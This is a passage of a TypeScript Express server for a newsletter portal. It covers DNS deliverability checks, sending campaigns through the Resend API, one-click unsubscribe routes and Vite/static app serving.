  const fromEmail = String(req.body?.fromEmail ?? '').trim().slice(0, 160);
  const replyTo = String(req.body?.replyTo ?? '').trim().slice(0, 160);
  const subject = String(req.body?.subject ?? '').trim().slice(0, 200);
  const bodyText = String(req.body?.bodyText ?? '').trim().slice(0, 20000);
  const physicalAddress = String(req.body?.physicalAddress ?? '').trim().slice(0, 300);

  const [
    domainTxtRes,
    sendTxtRes,
    sendMxRes,
    domainMxRes,
    dmarcDomainRes,
    dmarcRootRes,
    dkimRes,
    rootTxtRes,
    resendDomainInfo,
  ] = await Promise.all([
    queryDnsRecords(domain, 'TXT'),
    queryDnsRecords(`send.${domain}`, 'TXT'),
    queryDnsRecords(`send.${domain}`, 'MX'),
    queryDnsRecords(domain, 'MX'),
    queryDnsRecords(`_dmarc.${domain}`, 'TXT'),
    isSubdomain ? queryDnsRecords(`_dmarc.${rootDomain}`, 'TXT') : Promise.resolve({ records: [] as string[] }),
    queryDnsRecords(`resend._domainkey.${domain}`, 'TXT'),
    isSubdomain ? queryDnsRecords(rootDomain, 'TXT') : Promise.resolve({ records: [] as string[] }),
    (async () => {
      const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
      if (!resendApiKey) {
        return { configured: false, found: false };
      }
      try {
        const resp = await fetch('https://api.resend.com/domains', {
          headers: { Authorization: `Bearer ${resendApiKey}` },
          signal: AbortSignal.timeout(5000),
        });
        if (!resp.ok) {
          return { configured: true, found: false, error: `HTTP ${resp.status}` };
        }
        const json = (await resp.json()) as {
          data?: Array<{ name?: string; status?: string; region?: string }>;
        };
        const domains = Array.isArray(json.data) ? json.data : [];
        const match =
          domains.find((d) => String(d.name ?? '').toLowerCase() === domain) ||
          domains.find((d) => String(d.name ?? '').toLowerCase() === rootDomain);
        if (!match) {
          return { configured: true, found: false };
        }
        return {
          configured: true,
          found: true,
          name: match.name,
          status: match.status,
          region: match.region,
        };
      } catch (err) {
        return {
          configured: true,
          found: false,
          error: err instanceof Error ? err.message : 'Resend lookup failed',
        };
      }
    })(),
  ]);

  const dnsErrors = [
    domainTxtRes.error,
    sendTxtRes.error,
    dmarcDomainRes.error,
    dkimRes.error,
  ].filter(Boolean);

  const report = evaluateDeliverabilityRecords({
    domain,
    rootDomain,
    isSubdomain,
    fromEmail,
    replyTo,
    subject,
    bodyText,
    physicalAddress,
    dns: {
      domainTxt: domainTxtRes.records,
      sendSubdomainTxt: sendTxtRes.records,
      sendSubdomainMx: sendMxRes.records,
      domainMx: domainMxRes.records,
      dmarcDomainTxt: dmarcDomainRes.records,
      dmarcRootTxt: dmarcRootRes.records,
      dkimTxt: dkimRes.records,
      rootTxt: rootTxtRes.records,
      dnsLookupError: dnsErrors.length >= 3 ? dnsErrors[0] : undefined,
    },
    resendDomain: resendDomainInfo,
  });

  res.json({ report });
});

app.post('/api/admin/newsletter/send', async (req, res) => {
  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  if (!resendApiKey) {
    res.status(400).json({
      error:
        'RESEND_API_KEY is not configured in server Secrets. Add your Resend API key in environment secrets to send campaigns.',
    });
    return;
  }

  const mode = req.body?.mode === 'test' ? 'test' : 'broadcast';
  const campaignType = req.body?.campaignType === 'promotion' ? 'promotion' : 'newsletter';
  const fromName = String(req.body?.fromName ?? 'LOVE Updates').trim().slice(0, 120);
  const fromEmail = String(req.body?.fromEmail ?? '').trim().slice(0, 160);
  const replyTo = String(req.body?.replyTo ?? '').trim().slice(0, 160);
  const subject = String(req.body?.subject ?? '').trim().slice(0, 200);
  const previewText = String(req.body?.previewText ?? '').trim().slice(0, 200);
  const bodyText = String(req.body?.bodyText ?? '').trim().slice(0, 20000);
  const ctaLabel = String(req.body?.ctaLabel ?? '').trim().slice(0, 60);
  const ctaUrl = String(req.body?.ctaUrl ?? '').trim().slice(0, 400);
  const physicalAddress = String(req.body?.physicalAddress ?? '').trim().slice(0, 300);
  const rawTestInput = req.body?.testEmails ?? req.body?.testEmail ?? '';

  const emailPattern = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  if (!emailPattern.test(fromEmail)) {
    res.status(400).json({ error: 'Please provide a valid custom domain From email address.' });
    return;
  }
  if (replyTo && !emailPattern.test(replyTo)) {
    res.status(400).json({ error: 'Please provide a valid Reply-To email address.' });
    return;
  }
  if (!subject || !bodyText) {
    res.status(400).json({ error: 'Subject line and message body are required.' });
    return;
  }

  const parsedSeeds = mode === 'test' ? parseTestSeedEmails(rawTestInput) : { valid: [], invalid: [] };
  if (mode === 'test' && parsedSeeds.valid.length === 0) {
    res.status(400).json({
      error:
        parsedSeeds.invalid.length > 0
          ? `Invalid test email address: ${parsedSeeds.invalid[0]}`
          : 'Please enter at least one valid seed test email address (up to 5).',
    });
    return;
  }

  const baseUrl = getBaseAppUrl(req);
  const recipients =
    mode === 'test'
      ? parsedSeeds.valid.map((email) => ({
          email,
          name: 'Inbox Placement Test',
          unsubscribeToken: 'test-preview',
        }))
      : listNewsletterSubscribers().filter((s) => s.status === 'subscribed');

  if (recipients.length === 0) {
    res.status(400).json({ error: 'No active subscribed contacts found. Add subscribers first.' });
    return;
  }

  const payloads = recipients.map((r) =>
    buildResendEmailPayload({
      fromName,
      fromEmail,
      replyTo,
      toEmail: r.email,
      recipientName: r.name,
      subject: mode === 'test' ? `[TEST] ${subject}` : subject,
      previewText,
      bodyText,
      physicalAddress,
      unsubscribeUrl: `${baseUrl}/api/newsletter/unsubscribe?token=${encodeURIComponent(r.unsubscribeToken)}`,
      campaignType,
      ctaLabel,
      ctaUrl,
    })
  );

  let sentCount = 0;
  let failedCount = 0;
  const errors: string[] = [];

  // Send via Resend single or /emails/batch (up to 100 per batch)
  try {
    if (payloads.length === 1) {
      const resp = await fetch('https://api.resend.com/emails', {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${resendApiKey}`,
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(payloads[0]),
      });
      if (resp.ok) {
        sentCount = 1;
      } else {
        failedCount = 1;
        const errBody = await resp.text();
        errors.push(`Resend HTTP ${resp.status}: ${errBody.slice(0, 180)}`);
      }
    } else {
      for (let i = 0; i < payloads.length; i += 100) {
        const chunk = payloads.slice(i, i + 100);
        const resp = await fetch('https://api.resend.com/emails/batch', {
          method: 'POST',
          headers: {
            Authorization: `Bearer ${resendApiKey}`,
            'Content-Type': 'application/json',
          },
          body: JSON.stringify(chunk),
        });
        if (resp.ok) {
          sentCount += chunk.length;
        } else {
          failedCount += chunk.length;
          const errBody = await resp.text();
          errors.push(`Resend batch HTTP ${resp.status}: ${errBody.slice(0, 180)}`);
        }
      }
    }
  } catch (err) {
    failedCount = recipients.length - sentCount;
    errors.push(err instanceof Error ? err.message : 'Network error contacting Resend.');
  }

  const campaignStatus =
    failedCount === 0 ? 'sent' : sentCount > 0 ? 'partial' : 'failed';

  const campaign =
    mode === 'test'
      ? null
      : recordNewsletterCampaign({
          fromName,
          fromEmail,
          replyTo,
          subject,
          previewText,
          bodyText,
          physicalAddress,
          recipientCount: recipients.length,
          sentCount,
          failedCount,
          status: campaignStatus,
          errorSummary: errors.join('; ').slice(0, 300),
        });

  if (campaign) {
    broadcastEvent('newsletter_updated', {
      campaigns: listNewsletterCampaigns(),
    });
  }

  if (sentCount === 0) {
    res.status(502).json({
      error: errors[0] || 'Resend rejected the campaign request. Verify your sending domain in Resend.',
      campaign,
    });
    return;
  }

  res.json({
    sentCount,
    failedCount,
    testedAddresses: mode === 'test' ? parsedSeeds.valid : undefined,
    campaign,
    message:
      mode === 'test'
        ? `Sent inbox placement test to ${parsedSeeds.valid.join(', ')} via Resend.`
        : `Campaign sent via Resend: ${sentCount} delivered, ${failedCount} failed.`,
  });
});

// RFC-8058 One-Click Unsubscribe (POST for Gmail/mail clients, GET for human browser clicks)
app.post('/api/newsletter/unsubscribe', (req, res) => {
  const token = String(req.query.token ?? req.body?.token ?? '').trim();
  if (token === 'test-preview') {
    res.status(200).json({ ok: true, message: 'Test unsubscribe verified.' });
    return;
  }
  const updated = unsubscribeSubscriberByToken(token);
  if (!updated) {
    res.status(404).json({ error: 'Unsubscribe link not found or expired.' });
    return;
  }
  broadcastEvent('newsletter_updated', { subscribers: listNewsletterSubscribers() });
  res.status(200).json({ ok: true, email: updated.email });
});

app.get('/api/newsletter/unsubscribe', (req, res) => {
  const token = String(req.query.token ?? '').trim();
  if (token === 'test-preview') {
    res
      .status(200)
      .type('html')
      .send(
        '<!doctype html><html><body style="font-family:sans-serif;padding:40px;text-align:center;"><h2>Test Unsubscribe Preview</h2><p>One-click unsubscribe links work automatically for live subscribers.</p></body></html>'
      );
    return;
  }
  const updated = unsubscribeSubscriberByToken(token);
  if (!updated) {
    res
      .status(404)
      .type('html')
      .send(
        '<!doctype html><html><body style="font-family:sans-serif;padding:40px;text-align:center;"><h2>Invalid Unsubscribe Link</h2><p>This unsubscribe link is invalid or has already been removed.</p></body></html>'
      );
    return;
  }
  broadcastEvent('newsletter_updated', { subscribers: listNewsletterSubscribers() });
  res
    .status(200)
    .type('html')
    .send(
      `<!doctype html><html><body style="font-family:sans-serif;padding:40px;text-align:center;color:#1e293b;"><h2>You Have Been Unsubscribed</h2><p><strong>${escapeHtml(
        updated.email
      )}</strong> will no longer receive promotional newsletters.</p></body></html>`
    );
});

// ============================================================================
// VITE / STATIC SPA SERVING
// ============================================================================

async function startServer() {
  const httpServer = http.createServer(app);

  if (process.env.NODE_ENV !== 'production') {
    const { createServer } = await import('vite');
    const vite = await createServer({
      server: {
        middlewareMode: true,
        hmr: false,
        ws: false,
      },
      appType: 'spa',
    });

    app.get('/@vite/client', async (_req, res, next) => {
      try {
        const transformed = await vite.transformRequest('/@vite/client');
        if (!transformed) {
          next();
          return;
        }
        const safeCode = transformed.code.replace(
          'transport.connect(createHMRHandler(handleMessage));',
          '/* HMR WebSocket disabled */'
        );
        res.setHeader('Content-Type', 'application/javascript');
        res.send(safeCode);
      } catch {
        next();
      }
    });

    app.use(vite.middlewares);
  } else {
    const distDir = path.resolve(process.cwd(), 'dist');
    app.use(express.static(distDir));
    app.get('*', (_req, res) => {
      res.sendFile(path.join(distDir, 'index.html'));
    });
  }

  httpServer.listen(PORT, '0.0.0.0', () => {
    console.log(`LOVE Portal server listening on http://localhost:${PORT}`);
  });
}

startServer();
